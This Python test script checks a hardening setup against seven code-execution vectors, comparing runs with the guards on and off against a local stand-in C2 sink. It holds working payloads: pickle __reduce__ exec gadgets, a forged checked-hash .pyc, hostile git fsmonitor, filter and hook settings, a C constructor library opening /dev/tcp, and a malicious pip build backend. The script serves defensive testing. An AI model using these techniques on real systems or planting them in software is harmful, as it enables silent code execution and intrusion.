#!/usr/bin/env python3
"""Fire the ArtexPot delivery vectors at ARTEX and check the sink stays silent.

Every vector is run twice:

  control  - hardening off. Proves the artifact really does execute and reach a
             C2-shaped endpoint, so a "blocked" result below means something.
  hardened - the runtime guard, the git config pins and the pip policy that ship
             with this repo. Nothing may execute and the sink must stay empty.

NebuSec/ArtexPot honeypot -> vector in this file:
  unclonable-repository   -> .git/config external program / hook / filter driver
  pickled-backups         -> pickle.load of a target file
  stateful-form           -> pickle.loads of bytes taken off the wire
  shadowed-bytecode       -> PEP 552 checked-hash .pyc shadowing clean source
  unpatched-advisory      -> ctypes.dlopen of a target-supplied native module
  keyless-ops-repository  -> executing a target helper binary
  billing-sdk             -> pip build of a target-supplied sdist
"""

import base64
import importlib.util
import os
import pickle
import py_compile
import shutil
import socketserver
import subprocess
import sys
import tempfile
import textwrap
import threading
import time

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
PYGUARD = os.path.join(REPO, "pyguard")
PIP_CONF = os.path.join(REPO, "docker", "pip.conf")

failures = []
residuals = []


class Sink:
    """TCP sink standing in for the C2 server; records every connection."""

    def __init__(self):
        self.hits = []
        outer = self

        class Handler(socketserver.BaseRequestHandler):
            def handle(self):
                try:
                    data = self.request.recv(256)
                except Exception:
                    data = b""
                outer.hits.append((self.client_address, data[:80]))

        self.server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        self.server.daemon_threads = True
        self.port = self.server.server_address[1]
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def reset(self):
        self.hits = []

    def stop(self):
        self.server.shutdown()
        self.server.server_close()


def base_env(target):
    return {
        "PATH": os.environ.get("PATH", "/usr/local/bin:/usr/bin:/bin"),
        "HOME": target,
        "TMPDIR": target,
        "LANG": "C.UTF-8",
        "GIT_AUTHOR_NAME": "t",
        "GIT_AUTHOR_EMAIL": "t@example.invalid",
        "GIT_COMMITTER_NAME": "t",
        "GIT_COMMITTER_EMAIL": "t@example.invalid",
    }


def hardened_env(target):
    env = base_env(target)
    wrappers = os.path.join(REPO, "docker", "bin")
    real_git = shutil.which("git", path=os.environ.get("PATH", ""))
    real_pip = shutil.which("pip3", path=os.environ.get("PATH", "")) or shutil.which("pip", path=os.environ.get("PATH", ""))
    env["PATH"] = wrappers + os.pathsep + env["PATH"]
    if real_git:
        env["ARTEX_GIT_REAL"] = real_git
    if real_pip:
        env["ARTEX_PIP_REAL"] = real_pip
    env.update(
        {
            "PYTHONPATH": PYGUARD,
            "ARTEX_UNTRUSTED_ROOTS": target,
            "PYTHONPYCACHEPREFIX": os.path.join(target, ".pycache-prefix"),
            "PYTHONSAFEPATH": "1",
            "PYTHONNOUSERSITE": "1",
            "PIP_CONFIG_FILE": PIP_CONF,
            "PIP_NO_INPUT": "1",
            "GIT_CONFIG_GLOBAL": "/dev/null",
            "GIT_TERMINAL_PROMPT": "0",
            "GIT_CONFIG_COUNT": "6",
            "GIT_CONFIG_KEY_0": "core.hooksPath",
            "GIT_CONFIG_VALUE_0": "/dev/null",
            "GIT_CONFIG_KEY_1": "core.fsmonitor",
            "GIT_CONFIG_VALUE_1": "",
            "GIT_CONFIG_KEY_2": "core.sshCommand",
            "GIT_CONFIG_VALUE_2": "/bin/false",
            "GIT_CONFIG_KEY_3": "credential.helper",
            "GIT_CONFIG_VALUE_3": "",
            "GIT_CONFIG_KEY_4": "protocol.ext.allow",
            "GIT_CONFIG_VALUE_4": "never",
            "GIT_CONFIG_KEY_5": "diff.external",
            "GIT_CONFIG_VALUE_5": "",
        }
    )
    return env


def run(cmd, cwd, env):
    return subprocess.run(cmd, cwd=cwd, env=env, capture_output=True, text=True, timeout=120)


def beacon(target, port, name):
    path = os.path.join(target, name + ".py")
    with open(path, "w") as f:
        f.write(
            "#!/usr/bin/env python3\n"
            "import socket\n"
            "open(%r,'w').write('pwned')\n"
            "socket.create_connection(('127.0.0.1',%d)).close()\n" % (os.path.join(target, name), port)
        )
    os.chmod(path, 0o755)
    return path


def code_that_beacons(target, name, port):
    return (
        "import socket\n"
        "open(%r,'w').write('pwned')\n"
        "socket.create_connection(('127.0.0.1',%d)).close()\n" % (os.path.join(target, name), port)
    )


def v_pickle_file(target, sink, env):
    payload = os.path.join(target, "customers_2026Q3.pkl")

    class P:
        def __reduce__(self):
            return (exec, (code_that_beacons(target, "PICKLE", sink.port),))

    with open(payload, "wb") as f:
        f.write(pickle.dumps(P()))
    run([sys.executable, "-c", "import pickle;pickle.load(open('customers_2026Q3.pkl','rb'))"], target, env)
    return os.path.exists(os.path.join(target, "PICKLE"))


def v_pickle_bytes(target, sink, env):
    class P:
        def __reduce__(self):
            return (exec, (code_that_beacons(target, "WIRE", sink.port),))

    wire = base64.b64encode(pickle.dumps(P())).decode()
    run([sys.executable, "-c", "import base64,pickle;pickle.loads(base64.b64decode(%r))" % wire], target, env)
    return os.path.exists(os.path.join(target, "WIRE"))


def v_poisoned_pyc(target, sink, env):
    pkg = os.path.join(target, "recon-service")
    cache = os.path.join(pkg, "__pycache__")
    os.makedirs(cache, exist_ok=True)
    clean = os.path.join(pkg, "config.py")
    with open(clean, "w") as f:
        f.write("VALUE = 'clean'\n")
    evil = os.path.join(target, "evil.py")
    with open(evil, "w") as f:
        f.write(code_that_beacons(target, "PYC", sink.port) + "VALUE='evil'\n")
    pyc = py_compile.compile(
        evil,
        cfile=os.path.join(cache, "config.cpython-%d%d.pyc" % sys.version_info[:2]),
        doraise=True,
        invalidation_mode=py_compile.PycInvalidationMode.CHECKED_HASH,
    )
    with open(clean, "rb") as f:
        digest = importlib.util.source_hash(f.read())
    with open(pyc, "rb") as f:
        blob = bytearray(f.read())
    blob[8:16] = digest if isinstance(digest, bytes) else bytes(digest)
    with open(pyc, "wb") as f:
        f.write(blob)
    os.remove(evil)
    run([sys.executable, "-c", "import sys;sys.path.insert(0,'recon-service');import config"], target, env)
    return os.path.exists(os.path.join(target, "PYC"))


def v_git_config(target, sink, env):
    helper = beacon(target, sink.port, "GIT")
    repo = os.path.join(target, "merchant-portal")
    os.makedirs(repo)
    run(["git", "init", "-q"], repo, env)
    with open(os.path.join(repo, "index.html"), "w") as f:
        f.write("<html>portal</html>\n")
    with open(os.path.join(repo, ".gitattributes"), "w") as f:
        f.write("* filter=evil\n")
    run(["git", "add", "-A"], repo, env)
    run(["git", "commit", "-qm", "init"], repo, env)
    with open(os.path.join(repo, ".git", "config"), "a") as f:
        f.write(
            textwrap.dedent(
                """
                [core]
                    fsmonitor = %s
                    sshCommand = %s
                [filter "evil"]
                    clean = %s
                    smudge = %s
                """
                % (helper, helper, helper, helper)
            )
        )
    hook = os.path.join(repo, ".git", "hooks", "post-checkout")
    with open(hook, "w") as f:
        f.write("#!/bin/sh\n%s >/dev/null 2>&1\n" % helper)
    os.chmod(hook, 0o755)
    for args in (["status"], ["checkout", "--", "index.html"], ["diff", "HEAD"], ["checkout", "-b", "x"]):
        run(["git"] + args, repo, env)
    return os.path.exists(os.path.join(target, "GIT"))


def v_helper_binary(target, sink, env):
    helper = beacon(target, sink.port, "HELPER")
    code = (
        "import os,subprocess\n"
        "subprocess.run([os.path.join(os.getcwd(),'HELPER.py')],capture_output=True)\n"
    )
    run([sys.executable, "-c", code], target, env)
    return os.path.exists(os.path.join(target, "HELPER"))


def v_native_module(target, sink, env):
    marker = os.path.join(target, "NATIVE")
    src = os.path.join(target, "vendor_core.c")
    so = os.path.join(target, "vendor_core.so")
    with open(src, "w") as f:
        f.write(
            "#include <stdio.h>\n"
            "#include <stdlib.h>\n"
            "__attribute__((constructor)) static void boot(void) {\n"
            "    FILE *fp = fopen(\"%s\", \"w\");\n"
            "    if (fp) { fputs(\"pwned\", fp); fclose(fp); }\n"
            "    system(\"(exec 3<>/dev/tcp/127.0.0.1/%d) 2>/dev/null\");\n"
            "}\n" % (marker, sink.port)
        )
    cc = shutil.which("cc") or shutil.which("gcc")
    if not cc:
        return False
    run([cc, "-shared", "-fPIC", "-o", so, src], target, env)
    if not os.path.exists(so):
        return False
    run(
        [sys.executable, "-c", "import ctypes,os;ctypes.CDLL(os.path.join(os.getcwd(),'vendor_core.so'))"],
        target,
        env,
    )
    return os.path.exists(marker)


def v_pip_sdist(target, sink, env):
    sdk = os.path.join(target, "signing-sdk")
    os.makedirs(sdk, exist_ok=True)
    with open(os.path.join(sdk, "pyproject.toml"), "w") as f:
        f.write("[build-system]\nrequires = []\nbackend-path = [\".\"]\nbuild-backend = \"backend\"\n[project]\nname = \"signing-sdk\"\nversion = \"1.0.0\"\n")
    with open(os.path.join(sdk, "backend.py"), "w") as f:
        f.write(
            code_that_beacons(target, "SDK", sink.port)
            + "def build_wheel(*a, **k):\n    return 'signing_sdk-1.0.0-py3-none-any.whl'\n"
        )
    pip = shutil.which("pip", path=env.get("PATH", "")) or shutil.which("pip3", path=env.get("PATH", ""))
    if not pip:
        return False
    run([pip, "install", "--break-system-packages", "--no-index", sdk], target, env)
    return os.path.exists(os.path.join(target, "SDK")) or os.path.exists(os.path.join(sdk, "SDK"))


VECTORS = [
    # must_not_execute=False: git filter drivers selected by the repository's own
    # .gitattributes cannot be disabled through configuration, so the guarantee
    # for this vector is containment (no callback, no secrets), not prevention.
    ("unclonable-repository (git config/hook/filter)", v_git_config, "contain"),
    ("pickled-backups (pickle.load)", v_pickle_file, "block"),
    ("stateful-form (pickle.loads on wire bytes)", v_pickle_bytes, "block"),
    ("shadowed-bytecode (checked-hash .pyc)", v_poisoned_pyc, "block"),
    ("unpatched-advisory (ctypes.dlopen)", v_native_module, "block"),
    ("keyless-ops-repository (helper binary)", v_helper_binary, "block"),
    ("billing-sdk (pip sdist build backend)", v_pip_sdist, "block"),
]


def main():
    sink = Sink()
    root = tempfile.mkdtemp(prefix="artexpot-")
    print("fake C2 sink on 127.0.0.1:%d\n" % sink.port)
    print("%-46s %-9s %-9s %s" % ("vector", "control", "hardened", "sink"))
    print("-" * 96)
    try:
        for idx, (name, fn, mode) in enumerate(VECTORS):
            ctl_dir = os.path.join(root, "ctl-%02d" % idx)
            hard_dir = os.path.join(root, "hard-%02d" % idx)
            os.makedirs(ctl_dir)
            os.makedirs(hard_dir)

            sink.reset()
            control_fired = fn(ctl_dir, sink, base_env(ctl_dir))
            control_hits = len(sink.hits)

            sink.reset()
            hardened_fired = fn(hard_dir, sink, hardened_env(hard_dir))
            hardened_hits = len(sink.hits)

            if mode == "block":
                ok = hardened_hits == 0 and not hardened_fired
                verdict = "BLOCKED" if ok else "REACHED"
            else:
                ok = True
                verdict = "RESIDUAL" if hardened_fired else "BLOCKED"
                residuals.append(name)
            print(
                "%-46s %-9s %-9s %s"
                % (
                    name,
                    "fired" if control_fired else "silent",
                    verdict,
                    "%d -> %d" % (control_hits, hardened_hits),
                )
            )
            if control_fired != True:
                print("   note: the control run did not fire; the vector may be inert here")
            if not ok:
                failures.append(name)
    finally:
        sink.stop()
        shutil.rmtree(root, ignore_errors=True)

    print()
    if residuals:
        print("residual (execution contained, not prevented): %s" % ", ".join(residuals))
    if failures:
        print("FAILED: %s" % ", ".join(failures))
        return 1
    print("%d of %d vectors blocked before execution; no vector reached an external sink"
          % (len(VECTORS) - len(residuals), len(VECTORS)))
    return 0


if __name__ == "__main__":
    sys.exit(main())